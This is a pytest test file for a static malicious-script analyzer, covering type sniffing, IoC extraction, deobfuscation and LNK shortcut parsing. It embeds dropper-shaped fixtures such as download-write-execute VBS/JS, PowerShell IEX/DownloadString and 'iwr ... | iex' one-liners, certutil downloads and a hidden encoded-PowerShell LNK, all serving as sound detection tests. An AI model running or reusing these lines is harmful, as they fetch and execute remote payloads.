"""Static script analyzer: type detection, decoding, combos, IoCs and findings."""

from __future__ import annotations

import base64
import random
import struct

import pytest

from analyzers.script import (
    MIN_CLEAN_PREFIX_BYTES,
    analyze_script_file,
    detect_script_type,
    extract_script_iocs,
    match_script_combos,
    read_script_text,
    script_findings,
    split_clean_prefix,
)

_LNK_HEADER = b"\x4c\x00\x00\x00\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00\x46"


def _lnk_header(flags: int) -> bytes:
    """Builds the fixed 0x4C-byte Shell Link header around the LNK magic/CLSID."""
    return (
        _LNK_HEADER
        + struct.pack("<II", flags, 0x20)  # LinkFlags, FileAttributes
        + b"\x00" * 24  # times
        + struct.pack("<III", 0, 0, 1)  # FileSize, IconIndex, ShowCommand
        + struct.pack("<H", 0)  # HotKey
        + b"\x00" * 10  # reserved
    )


def _lnk_link_info(path: str, *, unicode: bool) -> bytes:
    """Builds a minimal LinkInfo carrying ``path`` (ANSI 0x1C or Unicode 0x24)."""
    if unicode:
        raw = path.encode("utf-16-le") + b"\x00\x00"
        return struct.pack("<IIIIIIIII", 0x24 + len(raw), 0x24, 1, 0, 0, 0, 0, 0x24, 0) + raw
    raw = path.encode("cp1252") + b"\x00"
    return struct.pack("<IIIIIII", 0x1C + len(raw), 0x1C, 1, 0, 0x1C, 0, 0) + raw


def _build_lnk(target: str, args: str, *, unicode: bool = True) -> bytes:
    """Assembles a synthetic LNK (header + LinkInfo target + StringData arguments)."""
    flags = 0x2 | 0x20 | (0x80 if unicode else 0)  # HasLinkInfo | HasArguments | IsUnicode
    raw_args = args.encode("utf-16-le") if unicode else args.encode("cp1252")
    return (
        _lnk_header(flags)
        + _lnk_link_info(target, unicode=unicode)
        + struct.pack("<H", len(args))
        + raw_args
        + b"\x00\x00\x00\x00"  # ExtraData terminal block
    )


def _write(tmp_path, name: str, data: bytes) -> str:
    path = tmp_path / name
    path.write_bytes(data)
    return str(path)


# --------------------------------------------------------------------------- #
# detect_script_type
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize(("name", "expected"), [
    ("a.js", "js"),
    ("a.jse", "js"),
    ("b.vbs", "vbs"),
    ("b.vbe", "vbs"),
    ("c.ps1", "ps1"),
    ("c.psm1", "ps1"),
    ("d.hta", "hta"),
    ("e.wsf", "wsf"),
    ("e.wsc", "wsf"),
    ("f.bat", "bat"),
    ("f.cmd", "bat"),
])
def test_detect_script_type_by_extension(tmp_path, name, expected):
    assert detect_script_type(_write(tmp_path, name, b"")) == expected


@pytest.mark.parametrize(("die_info", "expected"), [
    ({"file_type": "JavaScript"}, "js"),
    ({"language": "JScript"}, "js"),
    ({"detected": "VBScript"}, "vbs"),
    ({"language": "PowerShell"}, "ps1"),
    ({"file_type": "HTML Application"}, "hta"),
    ({"detected": "Windows Batch file"}, "bat"),
])
def test_detect_script_type_by_die_hint(tmp_path, die_info, expected):
    path = _write(tmp_path, "sample.bin", b"")
    assert detect_script_type(path, die_info) == expected


@pytest.mark.parametrize(("name", "data", "expected"), [
    ("js_note.txt", b"var x = 1;\nfunction f() { return x; }\n", "js"),
    ("vbs_note", b'Dim sh\nSet sh = CreateObject("WScript.Shell")\n', "vbs"),
    ("ps_note.txt", b"param($x)\n$env:TEMP\nNew-Object Net.WebClient\nInvoke-Expression $x\n", "ps1"),
    ("hta_note", b'<html><head><script language="vbscript">MsgBox 1</script></head></html>', "hta"),
    ("hta_app.txt", b'<html><head><HTA:APPLICATION ID="x"></head></html>', "hta"),
    ("wsf_note", b'<job id="x"><script language="jscript">WScript.Echo(1)</script></job>', "wsf"),
    ("bat_note.txt", b"@echo off\r\necho hello\r\n", "bat"),
])
def test_detect_script_type_by_content_sniff(tmp_path, name, data, expected):
    assert detect_script_type(_write(tmp_path, name, data)) == expected


def test_detect_script_type_lnk_magic(tmp_path):
    assert detect_script_type(_write(tmp_path, "shortcut.lnk", _LNK_HEADER + b"\x00" * 64)) == "lnk"
    # The header magic alone is enough, regardless of the extension.
    assert detect_script_type(_write(tmp_path, "blob.bin", _LNK_HEADER + b"\x00" * 64)) == "lnk"


def test_detect_script_type_lnk_without_magic_is_not_lnk(tmp_path):
    assert detect_script_type(_write(tmp_path, "note.lnk", b"just a plain text file\n")) is None


def test_detect_script_type_lnk_magic_wins_before_the_nul_filter(tmp_path):
    # A real LNK is a binary format full of NUL bytes; the magic check must come first.
    data = _build_lnk("C:\\Windows\\System32\\cmd.exe", "/c calc")
    assert b"\x00" in data
    assert detect_script_type(_write(tmp_path, "x.lnk", data)) == "lnk"
    assert detect_script_type(_write(tmp_path, "x.bin", data)) == "lnk"


def test_detect_script_type_lnk_extension_without_magic_is_none(tmp_path):
    data = b"\x00" + random.Random(7).randbytes(512)
    assert detect_script_type(_write(tmp_path, "x.lnk", data)) is None


def test_detect_script_type_binary_guard(tmp_path):
    assert detect_script_type(_write(tmp_path, "evil.js", b"MZ" + b"\x90" * 32)) is None
    assert detect_script_type(_write(tmp_path, "x.vbs", b"\x7fELF" + b"\x00" * 32)) is None


@pytest.mark.parametrize("magic", [
    b"%PDF-1.7",
    b"PK\x03\x04",
    b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1",
    b"\xfe\xed\xfa\xce",
    b"\xfe\xed\xfa\xcf",
    b"\xce\xfa\xed\xfe",
    b"\xcf\xfa\xed\xfe",
    b"\xca\xfe\xba\xbe",
    b"Rar!\x1a\x07",
    b"7z\xbc\xaf\x27\x1c",
    b"\x1f\x8b\x08",
])
def test_detect_script_type_rejects_non_script_magics(tmp_path, magic):
    # Script markers after the magic must not make a container/executable look like a script.
    data = magic + b"var x = 1;\nfunction f() {}\n"
    assert detect_script_type(_write(tmp_path, "evil.js", data)) is None


def test_detect_script_type_magic_beats_die_hint_and_extension(tmp_path):
    path = _write(tmp_path, "evil.ps1", b"%PDF-1.7\npowershell -enc SQBFAFgA\n")
    assert detect_script_type(path, {"language": "PowerShell"}) is None


def test_detect_script_type_binary_garbage_with_markers_is_not_script(tmp_path):
    data = b"\x00\x01var x = 1;\x00function f() {}\x00\xff\xfe\x80"
    assert detect_script_type(_write(tmp_path, "payload", data)) is None


def test_detect_script_type_utf16le_js_without_bom_is_sniffed(tmp_path):
    data = "var x = 1;\r\nfunction f() { return x; }\r\n".encode("utf-16-le")
    assert detect_script_type(_write(tmp_path, "payload", data)) == "js"


def test_detect_script_type_die_hint_requires_word_boundary(tmp_path):
    path = _write(tmp_path, "prose.txt", b"Plain prose about a chtab format note.\n")
    assert detect_script_type(path, {"detected": "chtab format"}) is None


def test_detect_script_type_plain_prose_is_not_a_script(tmp_path):
    assert detect_script_type(_write(tmp_path, "note.txt", b"This is a plain text note about nothing.\n")) is None


def test_detect_script_type_missing_file(tmp_path):
    assert detect_script_type(str(tmp_path / "missing.js")) is None


# --------------------------------------------------------------------------- #
# read_script_text
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize(("data", "expected"), [
    ("merhaba dünya".encode(), "merhaba dünya"),
    ("hello".encode("utf-8-sig"), "hello"),
    (b"\xff\xfe" + "hello".encode("utf-16-le"), "hello"),
    (b"\xfe\xff" + "hello".encode("utf-16-be"), "hello"),
    ("echo hi".encode("utf-16-le"), "echo hi"),
])
def test_read_script_text_decodings(tmp_path, data, expected):
    assert read_script_text(_write(tmp_path, "sample.bin", data)) == expected


def test_read_script_text_invalid_bytes_do_not_raise(tmp_path):
    text = read_script_text(_write(tmp_path, "broken.bin", b"abc\x80\xff\x81"))
    assert isinstance(text, str)


def test_read_script_text_respects_max_bytes(tmp_path):
    assert read_script_text(_write(tmp_path, "sample.txt", b"abcdef"), max_bytes=4) == "abcd"


def test_read_script_text_missing_file_returns_empty(tmp_path):
    assert read_script_text(str(tmp_path / "missing.ps1")) == ""


# --------------------------------------------------------------------------- #
# match_script_combos
# --------------------------------------------------------------------------- #
VBS_DROPPER = (
    'Set http = CreateObject("MSXML2.XMLHTTP")\n'
    'http.Open "GET", "http://example.com/payload", False\n'
    "http.Send\n"
    'Set stream = CreateObject("ADODB.Stream")\n'
    'stream.SaveToFile "update.exe"\n'
    'Set sh = CreateObject("WScript.Shell")\n'
    'sh.Run("update.exe")\n'
)


def test_vbs_download_write_execute_combo():
    assert "Download-Write-Execute" in match_script_combos(VBS_DROPPER)


def test_powershell_download_execute_combo():
    text = "IEX (New-Object Net.WebClient).DownloadString('http://example.com/a')"
    assert "Download-Execute (PowerShell)" in match_script_combos(text)
    assert "Download-Execute (PowerShell)" not in match_script_combos("net.webclient downloadstring only")


def test_iex_requires_word_boundary():
    assert "Download-Execute (PowerShell)" not in match_script_combos("net.webclient downloadstring index")
    assert "Download-Execute (PowerShell)" not in match_script_combos("net.webclient downloadstring xxiexxx")


def test_encoded_powershell_launch_combo():
    assert "Encoded PowerShell Launch" in match_script_combos("powershell -enc SQBFAFgA")
    assert "Encoded PowerShell Launch" in match_script_combos("powershell.exe -EncodedCommand SQBFAFgA")
    assert "Encoded PowerShell Launch" in match_script_combos("powershell -e JABX")


def test_encoding_flag_is_not_an_encoded_command():
    text = 'powershell.exe -NoProfile -Command "Out-File -Encoding utf8 out.txt"'
    assert "Encoded PowerShell Launch" not in match_script_combos(text)


def test_benign_script_matches_no_combo():
    assert match_script_combos('WScript.Echo "hello"\nconsole.log("hi")\n') == []


def test_lolbin_combo():
    assert "LOLBin Download (certutil)" in match_script_combos(
        "certutil -urlcache -split -f http://example.com/a.exe a.exe"
    )


# --------------------------------------------------------------------------- #
# extract_script_iocs
# --------------------------------------------------------------------------- #
def test_extract_iocs_strips_url_trailing_punctuation_and_dedupes():
    text = "fetch http://example.com/a.js); then http://example.com/a.js);"
    assert extract_script_iocs(text)["url"] == ["http://example.com/a.js"]


def test_extract_iocs_ip_filters():
    text = "192.0.2.5 198.51.100.9 127.0.0.1 0.0.0.0 255.255.255.255 1.2.3.4.5"
    assert extract_script_iocs(text)["ip"] == ["192.0.2.5", "198.51.100.9"]


def test_extract_iocs_progids_and_files_are_not_domains():
    text = (
        'CreateObject("WScript.Shell") CreateObject("ADODB.Stream") '
        'CreateObject("Scripting.FileSystemObject") CreateObject("MSXML2.XMLHTTP") '
        "payload.exe evil-domain.top"
    )
    assert extract_script_iocs(text)["domain"] == ["evil-domain.top"]


def test_extract_iocs_domain_inside_url_is_not_duplicated():
    text = "http://example.com/a and example.com and evil-domain.top"
    domains = extract_script_iocs(text)["domain"]
    assert "example.com" not in domains
    assert "evil-domain.top" in domains


def test_extract_iocs_domain_dedupe_uses_exact_url_hostnames():
    # "evil.com" is a raw substring of "notevil.com" but not a hostname of the URL.
    domains = extract_script_iocs("http://notevil.com/x and evil.com")["domain"]
    assert "evil.com" in domains
    assert "notevil.com" not in domains


def test_extract_iocs_ignores_schema_namespaces():
    text = "http://schemas.microsoft.com/x and www.w3.org and evil-domain.top"
    domains = extract_script_iocs(text)["domain"]
    assert "schemas.microsoft.com" not in domains
    assert "www.w3.org" not in domains
    assert "evil-domain.top" in domains


@pytest.mark.parametrize("domain", ["e.app", "t.io", "n.live", "r.link", "i.me", "ab.co"])
def test_extract_iocs_drops_minified_property_access_pseudo_domains(domain):
    # Minified/obfuscated JS property access must not be reported as a bare domain.
    assert extract_script_iocs(f"var x = {domain};")["domain"] == []


def test_extract_iocs_drops_minified_property_access_in_minified_source():
    text = "var a=e.app,b=t.io,c=n.live,d=r.link,f=i.me,g=ab.co,h=evil-domain.top,i=cdn.ab.co;"
    assert extract_script_iocs(text)["domain"] == ["evil-domain.top", "cdn.ab.co"]


@pytest.mark.parametrize("domain", ["evil-domain.top", "cdn.ab.co"])
def test_extract_iocs_keeps_plausible_bare_domains(domain):
    assert extract_script_iocs(f"beacon {domain} now")["domain"] == [domain]


def test_extract_iocs_three_label_domain_needs_two_char_label():
    # 3+ labels relax the label length to 2, but a single character is still rejected.
    domains = extract_script_iocs("cdn.ab.co and a.b.com")["domain"]
    assert domains == ["cdn.ab.co"]


@pytest.mark.parametrize("url", ["http://e.app/x", "http://t.io/x", "http://ab.co/y"])
def test_extract_iocs_short_hosts_in_urls_are_not_filtered(url):
    iocs = extract_script_iocs(url)
    assert iocs["url"] == [url]
    assert iocs["domain"] == []


# --------------------------------------------------------------------------- #
# script_findings / analyze_script_file
# --------------------------------------------------------------------------- #
FINDINGS_TEXT = (
    'Set http = CreateObject("MSXML2.XMLHTTP")\n'
    'Set stream = CreateObject("ADODB.Stream")\n'
    'CreateObject("WScript.Shell").Run("cmd /c calc")\n'
    "http://example.com/a 192.0.2.9 evil-domain.top\n"
)


def test_script_findings_fields_order_and_confidence():
    findings = script_findings(FINDINGS_TEXT, "vbs")
    combos = [f.value for f in findings if f.kind == "combo"]
    assert combos == match_script_combos(FINDINGS_TEXT)
    assert combos == sorted(combos)

    kinds = [f.kind for f in findings]
    assert kinds == ["combo"] * len(combos) + ["url", "ip", "domain"]
    assert [f.value for f in findings if f.kind == "url"] == ["http://example.com/a"]
    assert [f.value for f in findings if f.kind == "ip"] == ["192.0.2.9"]
    assert [f.value for f in findings if f.kind == "domain"] == ["evil-domain.top"]

    expected_confidence = {"combo": 0.8, "url": 0.7, "ip": 0.7, "domain": 0.5}
    for finding in findings:
        assert finding.source == "script"
        assert finding.address == ""
        assert finding.finding_id == ""
        assert finding.verified is True
        assert finding.confidence == expected_confidence[finding.kind]


def test_script_findings_empty_text():
    assert script_findings("", "js") == []


def test_analyze_script_file_lnk_returns_empty(tmp_path):
    path = _write(tmp_path, "shortcut.lnk", _LNK_HEADER + b"\x00" * 64)
    assert analyze_script_file(path, "lnk") == []


def test_analyze_script_file_js(tmp_path):
    path = _write(
        tmp_path,
        "sample.js",
        b"var u = 'http://example.com/a';\nfunction go() { return u; }\n",
    )
    findings = analyze_script_file(path, "js")
    assert any(f.kind == "url" and f.value == "http://example.com/a" for f in findings)
    assert all(f.source == "script" for f in findings)


def test_analyze_script_file_missing_path_returns_empty(tmp_path):
    assert analyze_script_file(str(tmp_path / "missing.js"), "js") == []


# --------------------------------------------------------------------------- #
# Deobfuscation integration
# --------------------------------------------------------------------------- #
def _b64(data: str | bytes) -> str:
    if isinstance(data, str):
        data = data.encode()
    return base64.b64encode(data).decode("ascii")


def _fake_pe() -> bytes:
    return b"MZ" + b"\x90" * 200 + b"This program cannot be run in DOS mode"


def test_deobf_does_not_duplicate_raw_url(tmp_path):
    hidden = _b64("Harmless note. " * 20 + "http://example.com/x")
    text = f'var u = "http://example.com/x";\nvar b = "{hidden}";\n'
    path = _write(tmp_path, "sample.js", text.encode())

    findings = analyze_script_file(path, "js")

    assert any(f.kind == "url" and f.value == "http://example.com/x" for f in findings)
    assert not any(f.kind == "deobf_url" and f.value == "http://example.com/x" for f in findings)


def test_deobf_combo_hidden_behind_charcodes_and_concat(tmp_path):
    text = (
        'Set sh = CreateObject(Chr(87) & Chr(83) & "cript.Shell")\n'
        'sh.Run("cmd /c calc")\n'
    )
    path = _write(tmp_path, "hidden.vbs", text.encode())

    findings = analyze_script_file(path, "vbs")

    combos = [f for f in findings if f.kind == "deobf_combo"]
    assert combos
    assert combos[0].value == "Script Host Spawn"
    assert combos[0].confidence == 0.8
    assert combos[0].source == "script"
    assert combos[0].address == ""


def test_deobf_embedded_pe_becomes_finding(tmp_path):
    text = f'var payload = "{_b64(_fake_pe())}";\n'
    path = _write(tmp_path, "dropper.js", text.encode())

    findings = analyze_script_file(path, "js")

    embedded = [f for f in findings if f.kind == "embedded_pe"]
    assert len(embedded) == 1
    assert embedded[0].value.startswith("sha256=")
    assert " size=" in embedded[0].value
    assert embedded[0].address == ""
    assert " via=base64" in embedded[0].value
    assert embedded[0].confidence == 0.9


def test_deobf_kill_switch_disables_deobf_findings(tmp_path, monkeypatch):
    monkeypatch.setenv("CROWBAR_SCRIPT_DEOBF", "0")
    text = (
        'var u = "http://example.com/x";\n'
        f'var payload = "{_b64(_fake_pe())}";\n'
        'Set sh = CreateObject(Chr(87) & Chr(83) & "cript.Shell")\n'
    )
    path = _write(tmp_path, "disabled.js", text.encode())

    findings = analyze_script_file(path, "js")

    assert any(f.kind == "url" for f in findings)  # raw analysis still runs
    assert not any(f.kind.startswith("deobf_") or f.kind.startswith("embedded_") for f in findings)


# --------------------------------------------------------------------------- #
# Binary / legacy-encoding type detection
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize("name", ["payload.ps1", "payload.bat", "payload.js"])
def test_detect_script_type_binary_nul_bytes_is_not_a_script(tmp_path, name):
    data = b"\x00" + random.Random(0).randbytes(256)
    assert detect_script_type(_write(tmp_path, name, data)) is None


def test_detect_script_type_legacy_code_page_vbs_is_still_vbs(tmp_path):
    text = 'MsgBox "caf\xe9 d\xe9j\xe0 \xfc\xf6\xe7"\n'
    data = text.encode("cp1252") * 20
    assert detect_script_type(_write(tmp_path, "legacy.vbs", data)) == "vbs"


def test_detect_script_type_utf16le_bom_ps1(tmp_path):
    data = b"\xff\xfe" + 'Write-Host "hello"\r\n'.encode("utf-16-le")
    assert detect_script_type(_write(tmp_path, "legacy.ps1", data)) == "ps1"


# --------------------------------------------------------------------------- #
# Encrypted payload findings
# --------------------------------------------------------------------------- #
# 45 bytes of input encode to exactly 60 base64 chars, so a multiple of 45 KiB
# also has no "=" padding and keeps every line chunk at the intended width.
_ENCRYPTED_BLOB_SIZE = 45 * 1500  # ~66 KiB, above MIN_ENCRYPTED_PAYLOAD_BYTES


def _random_bytes(size: int, seed: int = 0) -> bytes:
    return random.Random(seed).randbytes(size)


def test_analyze_script_file_encrypted_payload_finding(tmp_path):
    raw = _random_bytes(_ENCRYPTED_BLOB_SIZE)
    path = _write(tmp_path, "stage.js", f'var payload = "{_b64(raw)}";\n'.encode())

    findings = analyze_script_file(path, "js")

    encrypted = [f for f in findings if f.kind == "encrypted_payload"]
    assert len(encrypted) == 1
    finding = encrypted[0]
    assert finding.source == "script"
    assert finding.confidence == 0.3
    assert finding.address == ""
    assert finding.value.startswith("sha256=")
    assert " size=" in finding.value
    assert " via=base64" in finding.value


def test_analyze_script_file_small_blob_is_not_encrypted_payload(tmp_path):
    raw = _random_bytes(4096, seed=1)
    path = _write(tmp_path, "small.js", f'var payload = "{_b64(raw)}";\n'.encode())

    findings = analyze_script_file(path, "js")

    assert not any(f.kind == "encrypted_payload" for f in findings)


def test_analyze_script_file_kill_switch_disables_encrypted_payload(tmp_path, monkeypatch):
    monkeypatch.setenv("CROWBAR_SCRIPT_DEOBF", "0")
    raw = _random_bytes(_ENCRYPTED_BLOB_SIZE)
    path = _write(tmp_path, "disabled.js", f'var payload = "{_b64(raw)}";\n'.encode())

    findings = analyze_script_file(path, "js")

    assert not any(f.kind == "encrypted_payload" for f in findings)


def test_deobf_findings_have_no_address(tmp_path):
    hidden_text = (
        "Harmless note. " * 20 + "http://example.com/x 192.0.2.9 evil-domain.top"
    )
    text = "\n".join(
        [
            f'var t = "{_b64(hidden_text)}";',
            'WScript.Echo "sep";',
            f'var p = "{_b64(_fake_pe())}";',
            'WScript.Echo "sep";',
            f'var e = "{_b64(_random_bytes(_ENCRYPTED_BLOB_SIZE))}";',
            'WScript.Echo "sep";',
            'Set sh = CreateObject(Chr(87) & Chr(83) & "cript.Shell")',
            'sh.Run("cmd /c calc")',
        ]
    )
    path = _write(tmp_path, "mixed.js", text.encode())

    findings = analyze_script_file(path, "js")

    deobf_kinds = {
        "deobf_combo", "deobf_url", "deobf_ip", "deobf_domain",
        "embedded_pe", "encrypted_payload",
    }
    deobf_findings = [f for f in findings if f.kind in deobf_kinds]
    assert {f.kind for f in deobf_findings} == deobf_kinds
    assert all(f.address == "" for f in deobf_findings)


# --------------------------------------------------------------------------- #
# LNK analysis (statically parsed; the target is never executed or resolved)
# --------------------------------------------------------------------------- #
_LNK_POWERSHELL_TARGET = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
_LNK_POWERSHELL_PAYLOAD = "IEX (New-Object Net.WebClient).DownloadString('http://example.com/a')"


def _lnk_powershell_args() -> str:
    encoded = _b64(_LNK_POWERSHELL_PAYLOAD.encode("utf-16-le"))
    return f"-nop -w hidden -enc {encoded}"


def _idlist_item(data: bytes) -> bytes:
    """Wraps shell item data in its u16 ItemIDSize."""
    return struct.pack("<H", 2 + len(data)) + data


def _idlist_volume_item(drive: str) -> bytes:
    """Builds a 0x2F volume shell item."""
    return _idlist_item(b"\x2f" + drive.encode("cp1252") + b"\x00")


def _idlist_file_item(name: str) -> bytes:
    """Builds a 0x32 file entry shell item with an ANSI primary name."""
    header = struct.pack("<BBIIH", 0x32, 0, 0, 0, 0x20)
    primary = name.encode("cp1252") + b"\x00"
    if len(primary) % 2:
        primary += b"\x00"
    return _idlist_item(header + primary)


def _build_idlist_only_lnk(target: str, args: str) -> bytes:
    """Assembles a LNK whose target is only present in the LinkTargetIDList."""
    drive, *components = target.split("\\")
    items = _idlist_volume_item(drive + "\\")
    items += b"".join(_idlist_file_item(component) for component in components)
    items += b"\x00\x00"  # IDList terminator
    flags = 0x1 | 0x20 | 0x80  # HasLinkTargetIDList | HasArguments | IsUnicode
    return (
        _lnk_header(flags)
        + struct.pack("<H", len(items))
        + items
        + struct.pack("<H", len(args))
        + args.encode("utf-16-le")
        + b"\x00\x00\x00\x00"  # ExtraData terminal block
    )


def test_analyze_script_file_lnk_idlist_only_target(tmp_path):
    args = _lnk_powershell_args()
    path = _write(
        tmp_path,
        "idlist-only.lnk",
        _build_idlist_only_lnk(_LNK_POWERSHELL_TARGET, args),
    )

    findings = analyze_script_file(path, "lnk")

    pairs = {(f.kind, f.value) for f in findings}
    assert any(f.kind == "lnk_target" and f.value.endswith("powershell.exe") for f in findings)
    assert ("lnk_target", _LNK_POWERSHELL_TARGET) in pairs
    assert ("lnk_suspicious", "lolbin target") in pairs
    assert ("combo", "Encoded PowerShell Launch") in pairs


def test_analyze_script_file_lnk_powershell_encoded(tmp_path):
    args = _lnk_powershell_args()
    path = _write(tmp_path, "invoice.lnk", _build_lnk(_LNK_POWERSHELL_TARGET, args))

    findings = analyze_script_file(path, "lnk")

    kinds = {f.kind for f in findings}
    assert {"lnk_target", "lnk_args"} <= kinds
    assert ("lnk_suspicious", "lolbin target") in {(f.kind, f.value) for f in findings}
    assert ("lnk_target", _LNK_POWERSHELL_TARGET) in {(f.kind, f.value) for f in findings}
    assert ("lnk_args", args) in {(f.kind, f.value) for f in findings}
    assert ("combo", "Encoded PowerShell Launch") in {(f.kind, f.value) for f in findings}
    # The encoded payload must be deobfuscated: its decoded URL is a new finding.
    assert any(
        f.kind in {"deobf_combo", "deobf_url"} and "example.com" in f.value
        for f in findings
    )
    assert all(f.source == "script" for f in findings)
    assert all(f.address == "" for f in findings)


def test_analyze_script_file_lnk_powershell_encoded_ansi(tmp_path):
    args = _lnk_powershell_args()
    path = _write(tmp_path, "legacy.lnk", _build_lnk(_LNK_POWERSHELL_TARGET, args, unicode=False))

    findings = analyze_script_file(path, "lnk")

    assert any(f.kind == "lnk_target" and f.value == _LNK_POWERSHELL_TARGET for f in findings)
    assert any(f.kind == "combo" and f.value == "Encoded PowerShell Launch" for f in findings)


def test_analyze_script_file_lnk_kill_switch_disables_deobf(tmp_path, monkeypatch):
    monkeypatch.setenv("CROWBAR_SCRIPT_DEOBF", "0")
    path = _write(
        tmp_path,
        "invoice.lnk",
        _build_lnk(_LNK_POWERSHELL_TARGET, _lnk_powershell_args()),
    )

    findings = analyze_script_file(path, "lnk")

    assert any(f.kind == "lnk_target" for f in findings)  # raw analysis still runs
    assert any(f.kind == "combo" and f.value == "Encoded PowerShell Launch" for f in findings)
    assert not any(f.kind.startswith(("deobf_", "embedded_")) for f in findings)


def test_analyze_script_file_corrupt_lnk_returns_list(tmp_path):
    data = _LNK_HEADER + b"\x00" * (0x4C - len(_LNK_HEADER)) + b"\xff\x00" * 128
    findings = analyze_script_file(_write(tmp_path, "broken.lnk", data), "lnk")

    assert isinstance(findings, list)


def test_analyze_script_file_lnk_missing_file_returns_empty(tmp_path):
    assert analyze_script_file(str(tmp_path / "missing.lnk"), "lnk") == []


# --------------------------------------------------------------------------- #
# Scattered NULs (S-13), URL terminators, LNK deception
# --------------------------------------------------------------------------- #
_WSH_DROPPER = (
    'var x = new ActiveXObject("MSXML2.XMLHTTP");\n'
    'var s = new ActiveXObject("ADODB.Stream");\n'
    'var w = new ActiveXObject("WScript.Shell");\n'
    'w.Run("payload.exe");\n'
)


def _sprinkle_nuls(text: str, every: int) -> bytes:
    data = bytearray()
    for index, char in enumerate(text.encode("ascii")):
        data.append(char)
        if index % every == every - 1:
            data.append(0)
    return bytes(data)


@pytest.mark.parametrize("name", ["dropper.js", "dropper"])
def test_detect_script_type_tolerates_scattered_nuls(tmp_path, name):
    # ~0.4% NULs (one per 250 bytes) keep a text script on the script route.
    data = _sprinkle_nuls((_WSH_DROPPER + "// padding line\n") * 40, 250)
    assert 0 < data.count(0) / len(data) < 0.01
    assert detect_script_type(_write(tmp_path, name, data)) == "js"


def test_detect_script_type_too_many_nuls_is_not_a_script(tmp_path):
    data = _sprinkle_nuls(_WSH_DROPPER * 20, 20)  # ~5% NULs
    assert detect_script_type(_write(tmp_path, "dropper.js", data)) is None


@pytest.mark.parametrize("name", ["payload.ps1", "payload.js"])
def test_detect_script_type_random_blob_with_low_nul_ratio_is_not_a_script(tmp_path, name):
    # Random/encrypted bytes have ~0.39% NULs; the control-char ratio must reject them.
    data = random.Random(3).randbytes(64 * 1024)
    assert data.count(0) / len(data) < 0.01
    assert detect_script_type(_write(tmp_path, name, data)) is None


def test_scattered_nuls_cannot_split_combo_keywords(tmp_path):
    text = _WSH_DROPPER.replace("WScript.Shell", "WScr\x00ipt.Shell").replace(
        "ADODB.Stream", "ADO\x00DB.Stream"
    )
    data = (text + "// padding line to keep the NUL ratio low\n" * 40).encode("ascii")
    path = _write(tmp_path, "dropper.js", data)
    assert detect_script_type(path) == "js"
    findings = analyze_script_file(path, "js")
    assert ("combo", "Download-Write-Execute") in {(f.kind, f.value) for f in findings}


def test_url_is_cut_at_a_pipe():
    iocs = extract_script_iocs("powershell -c iwr http://203.0.113.9/a.ps1|iex")
    assert iocs["url"] == ["http://203.0.113.9/a.ps1"]


def _deception_kinds(findings):
    return {(f.kind, f.value) for f in findings if f.kind == "lnk_deception"}


def test_lnk_padded_arguments_emit_deception_signal(tmp_path):
    data = _build_lnk("C:\\Windows\\System32\\cmd.exe", " " * 200 + "/c start calc")
    findings = analyze_script_file(_write(tmp_path, "x.lnk", data), "lnk")
    assert _deception_kinds(findings) == {("lnk_deception", "padded arguments")}
    deception = [f for f in findings if f.kind == "lnk_deception"]
    assert all(f.confidence == 0.8 and f.address == "" for f in deception)


def test_lnk_plain_lolbin_target_has_no_deception_signal(tmp_path):
    data = _build_lnk("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "-NoLogo")
    findings = analyze_script_file(_write(tmp_path, "x.lnk", data), "lnk")
    assert ("lnk_suspicious", "lolbin target") in {(f.kind, f.value) for f in findings}
    assert _deception_kinds(findings) == set()


# --------------------------------------------------------------------------- #
# Clean script prefix with appended non-text data (S-13)
# --------------------------------------------------------------------------- #
# Harmless content shaped like a classic JS Download-Write-Execute dropper (never executed).
_APPENDED_JS_PREFIX = (
    'var http = new ActiveXObject("MSXML2.XMLHTTP");\n'
    'var stream = new ActiveXObject("ADODB.Stream");\n'
    'http.open("GET", "http://example.com/a", false);\n'
    "http.send();\n"
    "stream.Type = 1;\n"
    "stream.Open();\n"
    "stream.Write(http.ResponseBody);\n"
    'stream.SaveToFile("update.exe", 2);\n'
    'var shell = new ActiveXObject("WScript.Shell");\n'
    'shell.Run("update.exe");\n'
    + "".join(f"// padding line {index} keeps the clean prefix large enough\n" for index in range(60))
)
_APPENDED_JUNK_SEED = 1234


def _junk(size: int = 200 * 1024) -> bytes:
    return random.Random(_APPENDED_JUNK_SEED).randbytes(size)


def _clean_prefix_with_junk() -> bytes:
    return _APPENDED_JS_PREFIX.encode("ascii") + _junk()


def _fake_pe_header() -> bytes:
    """A minimal fake PE header: "MZ" whose e_lfanew (+0x3C) points at "PE\\0\\0"."""
    return b"MZ" + b"\x00" * 0x3A + struct.pack("<I", 0x40) + b"PE\x00\x00"


def _prefix_with_tail_marker(marker: bytes) -> bytes:
    junk = _junk()
    return _APPENDED_JS_PREFIX.encode("ascii") + junk[:1024] + marker + junk[1024:]


def test_split_clean_prefix_finds_the_script_prefix_before_junk():
    data = _clean_prefix_with_junk()
    prefix = split_clean_prefix(data)
    assert prefix is not None  # this seed's junk carries no embedded binary signature
    assert MIN_CLEAN_PREFIX_BYTES <= prefix <= len(_APPENDED_JS_PREFIX.encode("ascii"))
    assert len(data) - prefix >= 200 * 1024


def test_detect_script_type_accepts_clean_prefix_with_appended_junk(tmp_path):
    path = _write(tmp_path, "dropper.js", _clean_prefix_with_junk())
    assert detect_script_type(path) == "js"


def test_detect_script_type_appended_junk_without_script_extension_is_native(tmp_path):
    # Content sniffing is unchanged: no prefix rescue without a script extension.
    path = _write(tmp_path, "dropper", _clean_prefix_with_junk())
    assert detect_script_type(path) is None


def test_analyze_script_file_appended_junk_combo_and_finding(tmp_path):
    data = _clean_prefix_with_junk()
    findings = analyze_script_file(_write(tmp_path, "dropper.js", data), "js")

    assert ("combo", "Download-Write-Execute") in {(f.kind, f.value) for f in findings}
    appended = [f for f in findings if f.kind == "appended_data"]
    assert len(appended) == 1
    prefix = split_clean_prefix(data)
    assert prefix is not None
    assert appended[0].value.startswith(f"{len(data) - prefix} bytes")
    assert appended[0].source == "script"
    assert appended[0].address == ""
    assert appended[0].confidence == 0.3  # below the verdict's 0.7 evidence floor


def test_detect_script_type_appended_fake_pe_is_native(tmp_path):
    data = _prefix_with_tail_marker(_fake_pe_header())
